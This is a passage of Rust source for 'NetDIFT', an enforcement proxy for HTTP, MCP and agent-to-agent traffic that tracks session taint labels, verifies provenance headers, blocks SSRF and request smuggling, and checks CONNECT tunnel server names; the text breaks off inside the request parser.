//! Bounded HTTP/1.1, MCP, and A2A enforcement proxy server.

use crate::evaluator::{EvalDecision, EvalRequest, Evaluator};
use crate::lattice::{Confidentiality, Integrity, SecurityLabel};
use crate::policy::{normalize_host, OriginRole};
use crate::provenance::{AGENT_HEADER, DECLASSIFY_HEADER, PROVENANCE_HEADER, SESSION_HEADER};
use crate::store::{
    client_key_for, ProtocolKind, Verdict, CONNECT_CLOSED_RULE, MAX_SESSION_ID_LEN,
};
use crate::tls::{self, TlsStream};
use crate::tunnel;
use chrono::Utc;
use std::collections::{HashMap, HashSet};
use std::io::{ErrorKind, Read, Write};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, SocketAddr, TcpListener, TcpStream, ToSocketAddrs};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::Arc;
use std::thread::{self, JoinHandle};
use std::time::{Duration, Instant};

const HTTP_PORT: u16 = 80;
const HTTPS_PORT: u16 = 443;
const MAX_HEADER_BYTES: usize = 64 * 1024;
const MAX_BODY_BYTES: usize = 1024 * 1024;
const MAX_CHUNKED_WIRE_BYTES: usize = 2 * MAX_BODY_BYTES;
const MAX_CHUNK_COUNT: usize = 4096;
const MAX_RESPONSE_BYTES: usize = 4 * 1024 * 1024;
const MAX_HEADER_COUNT: usize = 128;
const MAX_CHUNK_LINE_BYTES: usize = 1024;
const MAX_TRAILER_BYTES: usize = 8 * 1024;

/// Configuration options for the NetDIFT HTTP/MCP/A2A proxy server.
#[derive(Debug, Clone, Default)]
pub struct ProxyOptions {
    pub host_overrides: HashMap<String, String>,
    pub default_session_id: String,
    pub default_agent_name: String,
    pub lock_session: bool,
    /// Bind every session to its client's monotonic taint floor so switching
    /// `X-NetDIFT-Session` values cannot shed taint (see [`client_key_for`]).
    pub bind_client_taint: bool,
}

/// Spawn the bounded HTTP/MCP/A2A enforcement proxy on `bind_addr`.
/// The returned handle finishes shortly after `stop` is set, and no connection is served after that.
pub fn spawn_proxy_server(
    bind_addr: &str,
    evaluator: Arc<Evaluator>,
    opts: ProxyOptions,
    stop: Arc<AtomicBool>,
) -> Result<(SocketAddr, JoinHandle<()>), String> {
    let tls_config = tls::client_config(&evaluator.policy().server.upstream_ca_file)?;
    let listener =
        TcpListener::bind(bind_addr).map_err(|e| format!("bind proxy TCP {bind_addr}: {e}"))?;
    let local_addr = listener
        .local_addr()
        .map_err(|e| format!("proxy local_addr: {e}"))?;
    let max_conns = evaluator.policy().server.max_connections.max(1);
    let active_conns = Arc::new(AtomicUsize::new(0));
    let opts = Arc::new(opts);

    let accept_stop = Arc::clone(&stop);
    let accept = thread::Builder::new()
        .name("netdift-proxy".to_string())
        .spawn(move || {
            let stop = accept_stop;
            while !stop.load(Ordering::Relaxed) {
                match listener.accept() {
                    Ok(_) if stop.load(Ordering::Relaxed) => break,
                    Ok((mut stream, peer)) => {
                        let permit = match ConnectionPermit::try_acquire(
                            Arc::clone(&active_conns),
                            max_conns,
                        ) {
                            Some(p) => p,
                            None => {
                                let _ = stream.set_write_timeout(Some(Duration::from_millis(500)));
                                let _ = write_json_error(
                                    &mut stream,
                                    503,
                                    "Service Unavailable",
                                    "max_connections_exceeded",
                                    "NetDIFT proxy connection capacity reached",
                                );
                                continue;
                            }
                        };

                        let eval = Arc::clone(&evaluator);
                        let options = Arc::clone(&opts);
                        let tls_config = Arc::clone(&tls_config);
                        let _ = thread::Builder::new()
                            .name("netdift-proxy-conn".to_string())
                            .spawn(move || {
                                let _permit = permit;
                                handle_client(stream, peer, &eval, &options, &tls_config);
                            });
                    }
                    Err(_) => {
                        if stop.load(Ordering::Relaxed) {
                            break;
                        }
                        thread::sleep(Duration::from_millis(25));
                    }
                }
            }
        })
        .map_err(|e| format!("spawn proxy thread: {e}"))?;
    let handle = thread::Builder::new()
        .name("netdift-proxy-stop".to_string())
        .spawn(move || stop_accepting(accept, local_addr, &stop))
        .map_err(|e| format!("spawn proxy stop thread: {e}"))?;

    Ok((local_addr, handle))
}

/// Return once `stop` is set and `accept` has ended.
///
/// `accept` blocks, so that a new connection never waits for a poll, and it cannot see `stop`
/// change. Connecting to `listener` wakes it. That fails if the address has been removed from
/// the machine, so this gives up after a second rather than hang the caller.
fn stop_accepting(accept: JoinHandle<()>, listener: SocketAddr, stop: &AtomicBool) {
    while !stop.load(Ordering::Relaxed) && !accept.is_finished() {
        thread::sleep(Duration::from_millis(25));
    }
    let deadline = Instant::now() + Duration::from_secs(1);
    while !accept.is_finished() && Instant::now() < deadline {
        let _ = TcpStream::connect_timeout(&wake_addr(listener), Duration::from_millis(250));
        thread::sleep(Duration::from_millis(5));
    }
    if accept.is_finished() {
        if let Err(panic) = accept.join() {
            std::panic::resume_unwind(panic);
        }
    }
}
/// Windows cannot connect to an unspecified address such as `0.0.0.0`.
fn wake_addr(mut listener: SocketAddr) -> SocketAddr {
    if listener.ip().is_unspecified() {
        listener.set_ip(match listener {
            SocketAddr::V4(_) => Ipv4Addr::LOCALHOST.into(),
            SocketAddr::V6(_) => Ipv6Addr::LOCALHOST.into(),
        });
    }
    listener
}

struct ConnectionPermit {
    counter: Arc<AtomicUsize>,
}

impl ConnectionPermit {
    fn try_acquire(counter: Arc<AtomicUsize>, limit: usize) -> Option<Self> {
        let mut current = counter.load(Ordering::Acquire);
        loop {
            if current >= limit {
                return None;
            }
            match counter.compare_exchange_weak(
                current,
                current + 1,
                Ordering::AcqRel,
                Ordering::Acquire,
            ) {
                Ok(_) => return Some(Self { counter }),
                Err(actual) => current = actual,
            }
        }
    }
}

impl Drop for ConnectionPermit {
    fn drop(&mut self) {
        self.counter.fetch_sub(1, Ordering::AcqRel);
    }
}

struct ParsedRequest {
    method: String,
    https: bool,
    target_host: String,
    target_port: u16,
    host_header: String,
    target_path: String,
    query_string: Option<String>,
    forward_path_and_query: String,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
    had_body_header: bool,
    /// Bytes a client sent after a `CONNECT` request without waiting for the reply.
    tunnel_data: Vec<u8>,
}

enum ParseError {
    BadRequest(String),
    HeaderTooLarge(String),
    PayloadTooLarge(String),
    NotImplemented(String),
    RequestTimeout(String),
    Closed,
}

enum ConnectError {
    SsrfBlocked(String),
    Io(String),
}

fn handle_client(
    mut client: TcpStream,
    peer: SocketAddr,
    evaluator: &Evaluator,
    opts: &ProxyOptions,
    tls_config: &Arc<rustls::ClientConfig>,
) {
    let timeout = Duration::from_millis(evaluator.policy().server.io_timeout_ms.max(100));
    let _ = client.set_read_timeout(Some(timeout));
    let _ = client.set_write_timeout(Some(timeout));
    let read_deadline = Instant::now() + timeout;

    let mut req = match read_and_parse_request(&mut client, read_deadline) {
        Ok(r) => r,
        Err(ParseError::Closed) => return,
        Err(ParseError::BadRequest(msg)) => {
            let _ = write_json_error(&mut client, 400, "Bad Request", "bad_request", &msg);
            return;
        }
        Err(ParseError::HeaderTooLarge(msg)) => {
            let _ = write_json_error(
                &mut client,
                431,
                "Request Header Fields Too Large",
                "header_too_large",
                &msg,
            );
            return;
        }
        Err(ParseError::PayloadTooLarge(msg)) => {
            let _ = write_json_error(
                &mut client,
                413,
                "Payload Too Large",
                "payload_too_large",
                &msg,
            );
            return;
        }
        Err(ParseError::NotImplemented(msg)) => {
            let _ = write_json_error(&mut client, 501, "Not Implemented", "not_implemented", &msg);
            return;
        }
        Err(ParseError::RequestTimeout(msg)) => {
            let _ = write_json_error(&mut client, 408, "Request Timeout", "request_timeout", &msg);
            return;
        }
    };

    // C1: Enforce session ID length <= 128 bytes and optional lock_session pinning.
    let session_id = if opts.lock_session {
        let locked = opts.default_session_id.trim();
        if locked.is_empty() {
            "default-session".to_string()
        } else {
            locked.to_string()
        }
    } else {
        match extract_unique_header(&req.headers, SESSION_HEADER) {
            Ok(Some(v)) => {
                let trimmed = v.trim();
                if v.len() > MAX_SESSION_ID_LEN || trimmed.len() > MAX_SESSION_ID_LEN {
                    let _ = write_json_error(
                        &mut client,
                        400,
                        "Bad Request",
                        "invalid_session_id",
                        &format!("{SESSION_HEADER} exceeds maximum {MAX_SESSION_ID_LEN} bytes"),
                    );
                    return;
                }
                if trimmed.is_empty() {
                    default_or(&opts.default_session_id, "default-session")
                } else {
                    trimmed.to_string()
                }
            }
            Ok(None) => default_or(&opts.default_session_id, "default-session"),
            Err(msg) => {
                let _ = write_json_error(&mut client, 400, "Bad Request", "duplicate_header", &msg);
                return;
            }
        }
    };

    let agent_name = match extract_unique_header(&req.headers, AGENT_HEADER) {
        Ok(Some(v)) if !v.trim().is_empty() => v.trim().to_string(),
        Ok(_) => default_or(&opts.default_agent_name, "default-agent"),
        Err(msg) => {
            let _ = write_json_error(&mut client, 400, "Bad Request", "duplicate_header", &msg);
            return;
        }
    };
    if opts.bind_client_taint
        && !evaluator.store().bind_client(
            &session_id,
            &agent_name,
            &client_key_for(peer.ip()),
            Utc::now(),
        )
    {
        let _ = write_json_error(
            &mut client,
            503,
            "Service Unavailable",
            "client_table_saturated",
            "NetDIFT client taint table saturated with active tainted clients",
        );
        return;
    }

    let inbound_provenance_header = match extract_unique_header(&req.headers, PROVENANCE_HEADER) {
        Ok(v) => v,
        Err(msg) => {
            let _ = write_json_error(&mut client, 400, "Bad Request", "duplicate_header", &msg);
            return;
        }
    };

    let declassify_header = match extract_unique_header(&req.headers, DECLASSIFY_HEADER) {
        Ok(v) => v,
        Err(msg) => {
            let _ = write_json_error(&mut client, 400, "Bad Request", "duplicate_header", &msg);
            return;
        }
    };

    let has_content_encoding = req
        .headers
        .iter()
        .any(|(k, v)| k.eq_ignore_ascii_case("content-encoding") && !v.trim().is_empty());

    let mcp_tool = Evaluator::extract_mcp_tool(&req.body);
    let eval_req = EvalRequest {
        session_id,
        agent_name,
        method: req.method.clone(),
        target_host: req.target_host.clone(),
        target_path: req.target_path.clone(),
        protocol_hint: ProtocolKind::Http,
        mcp_tool,
        inbound_provenance_header,
        declassify_header,
        query_string: req.query_string.clone(),
    };

    let decision = evaluator.evaluate_egress_with_body(
        &eval_req,
        if req.body.is_empty() {
            None
        } else {
            Some(&req.body)
        },
        has_content_encoding,
        Utc::now(),
    );

    if decision.verdict == Verdict::Block {
        write_blocked_response(
            &mut client,
            &decision.rule_id,
            &decision.reason,
            &eval_req.session_id,
            &eval_req.agent_name,
            &decision.origin.name,
            decision.label_after,
        );
        return;
    }

    if decision.origin.upstream_tls && !req.https && req.method != "CONNECT" {
        req.https = true;
        if req.target_port == HTTP_PORT {
            req.target_port = HTTPS_PORT;
        }
        req.host_header = format_host_header(&req.target_host, req.target_port, HTTPS_PORT);
    }

    // Allowed or Declassified: resolve upstream destination and enforce C2 SSRF IP guards.
    let (upstream_target, is_overridden) =
        resolve_upstream_addr(&req.target_host, req.target_port, opts);
    let block_private_ips = !is_overridden && decision.origin.role == OriginRole::External;
    let upstream_bytes =
        build_upstream_request(&req, decision.outbound_provenance_header.as_deref());

    let socket = match connect_upstream(&upstream_target, timeout, block_private_ips) {
        Ok(s) => s,
        Err(ConnectError::SsrfBlocked(msg)) => {
            write_blocked_response(
                &mut client,
                "ssrf_private_ip_block",
                &msg,
                &eval_req.session_id,
                &eval_req.agent_name,
                &decision.origin.name,
                decision.label_after,
            );
            return;
        }
        Err(ConnectError::Io(msg)) => {
            let _ = write_json_error(
                &mut client,
                502,
                "Bad Gateway",
                "upstream_connect_error",
                &msg,
            );
            return;
        }
    };

    if req.method == "CONNECT" {
        let client_key = opts.bind_client_taint.then(|| client_key_for(peer.ip()));
        run_tunnel(
            client,
            socket,
            req.tunnel_data,
            evaluator,
            &eval_req,
            &decision,
            client_key.as_deref(),
            timeout,
        );
        return;
    }

    let mut upstream = if req.https {
        let deadline = Instant::now() + timeout;
        match tls::connect(tls_config, &req.target_host, socket, deadline) {
            Ok(stream) => UpstreamStream::Tls(Box::new(stream)),
            Err(msg) => {
                let _ =
                    write_json_error(&mut client, 502, "Bad Gateway", "upstream_tls_error", &msg);
                return;
            }
        }
    } else {
        UpstreamStream::Plain(socket)
    };

    if let Err(err) = upstream
        .write_all(&upstream_bytes)
        .and_then(|_| upstream.flush())
    {
        let _ = write_json_error(
            &mut client,
            502,
            "Bad Gateway",
            "upstream_write_error",
            &format!("failed forwarding request to upstream: {err}"),
        );
        return;
    }

    let resp_deadline = Instant::now() + timeout;
    let raw_response = match read_upstream_response(&mut upstream, &req.method, resp_deadline) {
        Ok(resp) => resp,
        Err(msg) => {
            let _ = write_json_error(&mut client, 502, "Bad Gateway", "upstream_read_error", &msg);
            return;
        }
    };

    // Bidirectional A2A containment: if a PeerAgent returns X-NetDIFT-Provenance,
    // verify and monotonically join it into the calling session (fail-closed on forgery).
    let now = Utc::now();
    if decision.origin.role == OriginRole::PeerAgent {
        match extract_response_provenance_header(&raw_response) {
            Ok(Some(resp_prov)) => match evaluator.codec().verify_provenance(&resp_prov) {
                Ok(claim) => {
                    let inherit_origin = format!("peer-response:{}", claim.origin_agent);
                    let inherit_reason = format!(
                        "Inherited bidirectional A2A response provenance from {} (session {}, hop {}, root_cause={})",
                        claim.origin_agent, claim.origin_session, claim.hop_count, claim.root_cause
                    );
                    evaluator.store().join_label(
                        &eval_req.session_id,
                        &eval_req.agent_name,
                        claim.label(),
                        &inherit_origin,
                        &eval_req.target_host,
                        &eval_req.method,
                        &claim.root_cause,
                        Some(claim.origin_agent),
                        claim.hop_count,
                        &inherit_reason,
                        now,
                    );
                }
                Err(err) => {
                    if evaluator
                        .policy()
                        .enforcement
                        .fail_closed_on_forged_provenance
                    {
                        let reason = format!(
                            "Forged peer response {PROVENANCE_HEADER} rejected (fail-closed): {err}"
                        );
                        let (_prior, after) = evaluator.store().join_label(
                            &eval_req.session_id,
                            &eval_req.agent_name,
                            SecurityLabel::new(Integrity::Untrusted, Confidentiality::Public),
                            "forged-peer-response-provenance",
                            &eval_req.target_host,
                            &eval_req.method,
                            &eval_req.target_path,
                            None,
                            0,
                            &reason,
                            now,
                        );
                        write_blocked_response(
                            &mut client,
                            "forged_provenance_header",
                            &reason,
                            &eval_req.session_id,
                            &eval_req.agent_name,
                            &decision.origin.name,
                            after,
                        );
                        return;
                    }
                }
            },
            Ok(None) => {}
            Err(msg) => {
                if evaluator
                    .policy()
                    .enforcement
                    .fail_closed_on_forged_provenance
                {
                    let (_prior, after) = evaluator.store().join_label(
                        &eval_req.session_id,
                        &eval_req.agent_name,
                        SecurityLabel::new(Integrity::Untrusted, Confidentiality::Public),
                        "forged-peer-response-provenance",
                        &eval_req.target_host,
                        &eval_req.method,
                        &eval_req.target_path,
                        None,
                        0,
                        &msg,
                        now,
                    );
                    write_blocked_response(
                        &mut client,
                        "forged_provenance_header",
                        &msg,
                        &eval_req.session_id,
                        &eval_req.agent_name,
                        &decision.origin.name,
                        after,
                    );
                    return;
                }
            }
        }
    }

    // Monotonically taint session with the upstream origin's security label.
    evaluator.record_ingress_response(
        &eval_req.session_id,
        &eval_req.agent_name,
        &decision.origin,
        &eval_req.target_host,
        &eval_req.method,
        &eval_req.target_path,
        now,
    );

    let verdict_str = match decision.verdict {
        Verdict::Declassified => "declassified",
        Verdict::Allow => "allowed",
        Verdict::Block => "blocked",
    };
    let final_response = rewrite_response_verdict_header(&raw_response, verdict_str);

    let _ = client.write_all(&final_response);
    let _ = client.flush();
}

/// Serve an approved `CONNECT` request: verify that the client starts TLS for the approved
/// host, then relay bytes for as long as policy still allows the tunnel.
#[allow(clippy::too_many_arguments)]
fn run_tunnel(
    mut client: TcpStream,
    upstream: TcpStream,
    mut hello: Vec<u8>,
    evaluator: &Evaluator,
    req: &EvalRequest,
    decision: &EvalDecision,
    client_key: Option<&str>,
    timeout: Duration,
) {
    let started = Instant::now();
    let store = evaluator.store();
    let origin = &decision.origin;
    let label_before = store.current_label(&req.session_id, Utc::now());

    // Refreshes the client floor and joins the origin's label every time, so taint picked up
    // by any of the client's sessions counts and the labels cannot expire mid-tunnel.
    let permit = || {
        let now = Utc::now();
        if let Some(key) = client_key {
            if !store.bind_client(&req.session_id, &req.agent_name, key, now) {
                return Err((
                    "client_table_saturated",
                    "Client taint table is saturated with active tainted clients".to_string(),
                ));
            }
        }
        let (_, label) = evaluator.record_ingress_response(
            &req.session_id,
            &req.agent_name,
            origin,
            &req.target_host,
            &req.method,
            &req.target_path,
            now,
        );
        match evaluator.connect_rule(label, origin, &req.target_host) {
            Some(blocked) => Err(blocked),
            None => Ok(()),
        }
    };
    let record = |verdict, rule_id: &str, reason: &str| {
        let now = Utc::now();
        store.record_event(
            &req.session_id,
            &req.agent_name,
            decision.effective_protocol,
            &req.method,
            &req.target_host,
            &req.target_path,
            &origin.name,
            None,
            verdict,
            rule_id,
            reason,
            label_before,
            store.current_label(&req.session_id, now),
            None,
            None,
            0,
            now,
        );
    };

    if let Err((rule_id, reason)) = permit() {
        record(Verdict::Block, rule_id, &reason);
        write_blocked_response(
            &mut client,
            rule_id,
            &reason,
            &req.session_id,
            &req.agent_name,
            &origin.name,
            store.current_label(&req.session_id, Utc::now()),
        );
        return;
    }
    if client
        .write_all(b"HTTP/1.1 200 Connection Established\r\n\r\n")
        .is_err()
    {
        return;
    }

    let checked = read_client_hello(&mut client, &mut hello, Instant::now() + timeout).map(|h| {
        h.map_err(|msg| ("connect_handshake_refused", msg))
            .and_then(|h| {
                if h.encrypted && !origin.accepts_encrypted_client_hello() {
                    let hint = if origin.can_accept_encrypted_client_hello() {
                        "to accept it, set allow_encrypted_client_hello: true on the origin"
                    } else {
                        "it can only be accepted on an untrusted external origin without allow_egress_in_trifecta"
                    };
                    return Err((
                        "connect_handshake_refused",
                        format!("the client uses Encrypted Client Hello, which can hide the real server name; {hint}"),
                    ));
                }
                tunnel::check_server_name(&h, &req.target_host)
                    .map_err(|msg| ("connect_server_name_mismatch", msg))?;
                Ok(h.encrypted)
            })
    });
    // Goes first, because stored reasons are cut off at 256 characters.
    let mut hidden_name_note = "";
    let relayed = match checked {
        Some(Ok(encrypted)) => {
            if encrypted {
                hidden_name_note = "Encrypted Client Hello present, real site name unproven. ";
            }
            let idle = evaluator.policy().server.tunnel_idle_timeout_seconds.max(1);
            tunnel::relay(
                &client,
                &upstream,
                &hello,
                Duration::from_secs(idle),
                permit,
            )
        }
        Some(Err((rule_id, msg))) => {
            let reason = format!("CONNECT tunnel to {} refused: {msg}", req.target_path);
            record(Verdict::Block, rule_id, &reason);
            let _ = client.write_all(&tunnel::TLS_ALERT_ACCESS_DENIED);
            return;
        }
        None => tunnel::Relayed {
            sent: 0,
            received: 0,
            refused: None,
        },
    };

    let traffic = format!(
        "after {:.1}s, {} bytes sent and {} bytes received",
        started.elapsed().as_secs_f64(),
        relayed.sent,
        relayed.received
    );
    match relayed.refused {
        Some((rule_id, reason)) => record(
            Verdict::Block,
            rule_id,
            &format!("{hidden_name_note}Tunnel cut {traffic}: {reason}"),
        ),
        None => record(
            Verdict::Allow,
            CONNECT_CLOSED_RULE,
            &format!(
                "{hidden_name_note}Tunnel closed {traffic}: {}",
                req.target_path
            ),
        ),
    }
}

/// Read into `buf` until it holds a complete ClientHello. Returns `None` if the client goes
/// away or stalls first, and an inner error if what it sent is unacceptable.
fn read_client_hello(
    client: &mut TcpStream,
    buf: &mut Vec<u8>,
    deadline: Instant,
) -> Option<Result<tunnel::ClientHello, String>> {
    let mut tmp = [0u8; 4096];
    loop {
        match tunnel::parse_client_hello(buf) {
            Ok(Some(hello)) => return Some(Ok(hello)),
            Err(msg) => return Some(Err(msg)),
            Ok(None) if buf.len() > tunnel::MAX_CLIENT_HELLO_BYTES => {
                return Some(Err("TLS ClientHello is too large".to_string()));
            }
            Ok(None) => {}
        }
        client.apply_deadline(deadline).ok()?;
        match client.read(&mut tmp) {
            Ok(n) if n > 0 => buf.extend_from_slice(&tmp[..n]),
            _ => return None,
        }
    }
}

fn default_or(raw: &str, fallback: &str) -> String {
    let t = raw.trim();
    if t.is_empty() {
        fallback.to_string()
    } else {
        t.to_string()
    }
}

fn write_blocked_response(
    client: &mut TcpStream,
    rule_id: &str,
    reason: &str,
    session_id: &str,
    agent_name: &str,
    origin_name: &str,
    label: SecurityLabel,
) {
    let body = serde_json::json!({
        "error": "blocked_by_netdift",
        "verdict": "blocked",
        "rule_id": rule_id,
        "reason": reason,
        "session_id": session_id,
        "agent_name": agent_name,
        "origin": origin_name,
        "label": {
            "integrity": label.integrity,
            "confidentiality": label.confidentiality,
            "posture": label.posture_badge(),
        }
    })
    .to_string();

    let safe_rule = sanitize_header_value(rule_id);
    let safe_posture = sanitize_header_value(label.posture_badge());
    let resp = format!(
        "HTTP/1.1 403 Forbidden\r\n\
         Content-Type: application/json\r\n\
         Content-Length: {}\r\n\
         X-NetDIFT-Verdict: blocked\r\n\
         X-NetDIFT-Rule: {}\r\n\
         X-NetDIFT-Posture: {}\r\n\
         Connection: close\r\n\
         \r\n\
         {}",
        body.len(),
        safe_rule,
        safe_posture,
        body
    );
    let _ = client.write_all(resp.as_bytes());
    let _ = client.flush();
}

/// A readable stream whose next read can be bounded by an absolute deadline.
/// Implemented for `TcpStream`; the fuzzing harness supplies an in-memory stream.
trait DeadlineStream: Read {
    fn apply_deadline(&mut self, deadline: Instant) -> Result<(), String>;
}

impl DeadlineStream for TcpStream {
    fn apply_deadline(&mut self, deadline: Instant) -> Result<(), String> {
        let remaining = deadline.saturating_duration_since(Instant::now());
        if remaining.is_zero() {
            return Err("I/O deadline exceeded".to_string());
        }
        let _ = self.set_read_timeout(Some(remaining));
        Ok(())
    }
}

enum UpstreamStream {
    Plain(TcpStream),
    Tls(Box<TlsStream>),
}

impl Read for UpstreamStream {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        match self {
            Self::Plain(s) => s.read(buf),
            Self::Tls(s) => s.read(buf),
        }
    }
}

impl Write for UpstreamStream {
    fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
        match self {
            Self::Plain(s) => s.write(buf),
            Self::Tls(s) => s.write(buf),
        }
    }

    fn flush(&mut self) -> std::io::Result<()> {
        match self {
            Self::Plain(s) => s.flush(),
            Self::Tls(s) => s.flush(),
        }
    }
}

impl DeadlineStream for UpstreamStream {
    fn apply_deadline(&mut self, deadline: Instant) -> Result<(), String> {
        match self {
            Self::Plain(s) => s.apply_deadline(deadline),
            Self::Tls(s) => {
                s.sock.deadline = deadline;
                Ok(())
            }
        }
    }
}

fn read_and_parse_request<S: DeadlineStream>(
    stream: &mut S,
    deadline: Instant,
) -> Result<ParsedRequest, ParseError> {
    let mut buf = Vec::with_capacity(4096);
    let mut tmp = [0u8; 4096];

    let header_end = loop {
        if let Some(pos) = find_double_crlf(&buf) {
            break pos;
        }
        if buf.len() > MAX_HEADER_BYTES {
            return Err(ParseError::HeaderTooLarge(format!(
                "HTTP headers exceed {MAX_HEADER_BYTES} byte limit"
            )));
        }
        if let Err(msg) = stream.apply_deadline(deadline) {
            return Err(ParseError::RequestTimeout(msg));
        }
        match stream.read(&mut tmp) {
            Ok(0) => {
                if buf.is_empty() {
                    return Err(ParseError::Closed);
                }
                return Err(ParseError::BadRequest(
                    "unexpected EOF before end of HTTP headers".to_string(),
                ));
            }
            Ok(n) => {
                buf.extend_from_slice(&tmp[..n]);
                if buf.len() > MAX_HEADER_BYTES && find_double_crlf(&buf).is_none() {
                    return Err(ParseError::HeaderTooLarge(format!(
                        "HTTP headers exceed {MAX_HEADER_BYTES} byte limit"
                    )));
                }
            }
            Err(err)
                if err.kind() == ErrorKind::TimedOut || err.kind() == ErrorKind::WouldBlock =>
            {
                return Err(ParseError::RequestTimeout(format!(
                    "timed out reading HTTP request headers: {err}"
                )));
            }
            Err(err) => {
                return Err(ParseError::BadRequest(format!(
                    "failed reading HTTP request headers: {err}"
                )));
            }
        }
    };

    if header_end > MAX_HEADER_BYTES {
        return Err(ParseError::HeaderTooLarge(format!(
            "HTTP headers exceed {MAX_HEADER_BYTES} byte limit"
        )));
    }

    let head_bytes = &buf[..header_end];
    let head_str = std::str::from_utf8(head_bytes)
        .map_err(|_| ParseError::BadRequest("HTTP headers contain invalid UTF-8".to_string()))?;

    let mut lines = head_str.split("\r\n");
    let request_line = lines
        .next()
        .ok_or_else(|| ParseError::BadRequest("missing HTTP request line".to_string()))?;

    let mut req_parts = request_line.split(' ');
    let method_raw = req_parts
        .next()
        .ok_or_else(|| ParseError::BadRequest("missing HTTP method".to_string()))?;
    let target_raw = req_parts
        .next()
        .ok_or_else(|| ParseError::BadRequest("missing HTTP request target".to_string()))?;
    let version = req_parts
        .next()
        .ok_or_else(|| ParseError::BadRequest("missing HTTP version".to_string()))?;
    if req_parts.next().is_some() {
        return Err(ParseError::BadRequest(
            "malformed HTTP request line (extra whitespace)".to_string(),
        ));
    }

    if method_raw.is_empty()
        || method_raw.len() > 16
        || !method_raw.bytes().all(|b| b.is_ascii_alphabetic())
    {
        return Err(ParseError::BadRequest("invalid HTTP method".to_string()));
    }
    let method = method_raw.to_ascii_uppercase();
    if version != "HTTP/1.1" && version != "HTTP/1.0" {
        return Err(ParseError::BadRequest(format!(
            "unsupported HTTP version {version:?}"
        )));
    }
    if target_raw.is_empty() || target_raw.bytes().any(|b| b < 0x21 || b == 0x7f) {
        return Err(ParseError::BadRequest(
            "invalid characters in HTTP request target".to_string(),
        ));
    }

    let mut headers: Vec<(String, String)> = Vec::new();
    let mut content_lengths: Vec<usize> = Vec::new();
    let mut transfer_encodings: Vec<String> = Vec::new();
    let mut saw_transfer_encoding_header = false;
    let mut host_headers: Vec<String> = Vec::new();

    for line in lines {
        if line.is_empty() {
            continue;
        }
        if headers.len() >= MAX_HEADER_COUNT {
            return Err(ParseError::HeaderTooLarge(format!(
                "header count exceeds maximum {MAX_HEADER_COUNT}"
            )));
        }
        if line.contains('\r') || line.contains('\n') {
            return Err(ParseError::BadRequest(
                "bare CR/LF inside HTTP header".to_string(),
            ));
        }
        let (name, val) = line
            .split_once(':')
            .ok_or_else(|| ParseError::BadRequest("malformed HTTP header line".to_string()))?;
        if name.is_empty()
            || !name
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.'))
        {
            return Err(ParseError::BadRequest(format!(
                "invalid HTTP header name {name:?}"
            )));
        }
        // Reject ASCII control characters inside header values (allow SP and HTAB only).
        if val.bytes().any(|b| (b < 0x20 && b != b'\t') || b == 0x7f) {
            return Err(ParseError::BadRequest(format!(
                "control character in HTTP header {name:?}"
            )));
        }
        let val_trimmed = val.trim();

        if name.eq_ignore_ascii_case("content-length") {
            for part in val_trimmed.split(',') {
                let p = part.trim();
                if p.is_empty() || !p.bytes().all(|b| b.is_ascii_digit()) {
                    return Err(ParseError::BadRequest(format!(
                        "invalid Content-Length value {p:?}"
                    )));
                }
                let parsed = p.parse::<usize>().map_err(|_| {
                    ParseError::BadRequest(format!("Content-Length overflow {p:?}"))
                })?;
                content_lengths.push(parsed);
            }
        } else if name.eq_ignore_ascii_case("transfer-encoding") {
            saw_transfer_encoding_header = true;
            if val_trimmed.is_empty() {
                return Err(ParseError::BadRequest(
                    "empty Transfer-Encoding header rejected".to_string(),
                ));
            }
            for part in val_trimmed.split(',') {
                let p = part.trim().to_ascii_lowercase();
                if p.is_empty() {
                    return Err(ParseError::BadRequest(
                        "empty coding token in Transfer-Encoding header".to_string(),
                    ));
                }
                transfer_encodings.push(p);
            }
        } else if name.eq_ignore_ascii_case("host") {
            host_headers.push(val_trimmed.to_string());
        }

        headers.push((name.to_string(), val_trimmed.to_string()));
    }

    // Strict RFC 9112 request smuggling guards.
    if saw_transfer_encoding_header && version == "HTTP/1.0" {
        return Err(ParseError::BadRequest(
            "Transfer-Encoding is not permitted in HTTP/1.0".to_string(),
        ));
    }
    if !content_lengths.is_empty() && saw_transfer_encoding_header {
        return Err(ParseError::BadRequest(
            "conflicting Content-Length and Transfer-Encoding headers rejected".to_string(),
        ));
    }
    if content_lengths.len() > 1 {
        let first = content_lengths[0];
        if content_lengths.iter().any(|&v| v != first) {
            return Err(ParseError::BadRequest(
                "conflicting Content-Length header values rejected".to_string(),
            ));
        }
    }
    if transfer_encodings.len() > 1 {
        return Err(ParseError::BadRequest(
            "multiple Transfer-Encoding codings rejected".to_string(),
        ));
    }
    let is_chunked = match transfer_encodings.first().map(String::as_str) {
        None => false,
        Some("chunked") => true,
        Some(other) => {
            return Err(ParseError::NotImplemented(format!(
                "unsupported Transfer-Encoding {other:?}"
            )));
        }
    };

    if host_headers.len() > 1 {
        return Err(ParseError::BadRequest(
            "duplicate Host headers rejected".to_string(),
        ));
    }

    if method == "CONNECT" {
        if !content_lengths.is_empty() || saw_transfer_encoding_header {
            return Err(ParseError::BadRequest(
                "CONNECT requests cannot have a body".to_string(),
            ));
        }
        // Port 0 never parses, so it marks a target without an explicit port.
        let (target_host, target_port) = parse_authority(target_raw, 0)?;
        if target_port == 0 {
            return Err(ParseError::BadRequest(
                "CONNECT target must be host:port".to_string(),
            ));
        }
        if let Some(host_hdr) = host_headers.first().filter(|h| !h.is_empty()) {
            let (hdr_host, _) = parse_authority(host_hdr, target_port)?;
            if hdr_host != target_host {
                return Err(ParseError::BadRequest(format!(
                    "Host header ({hdr_host}) does not match CONNECT target ({target_host})"
                )));
            }
        }
        let authority = format_host_header(&target_host, target_port, 0);
        return Ok(ParsedRequest {
            method,
            https: false,
            target_host,
            target_port,
            host_header: authority.clone(),
            target_path: authority.clone(),
            query_string: None,
            forward_path_and_query: authority,
            headers,
            body: Vec::new(),
            had_body_header: false,
            tunnel_data: buf[header_end + 4..].to_vec(),
        });
    }

    // Resolve target host, port, path, and query string from absolute-form or origin-form.
    let ParsedTarget {
        https,
        host: target_host,
        port: target_port,
        host_header,
        path_and_query: forward_path_and_query,
    } = parse_target(target_raw, host_headers.first().map(String::as_str))?;

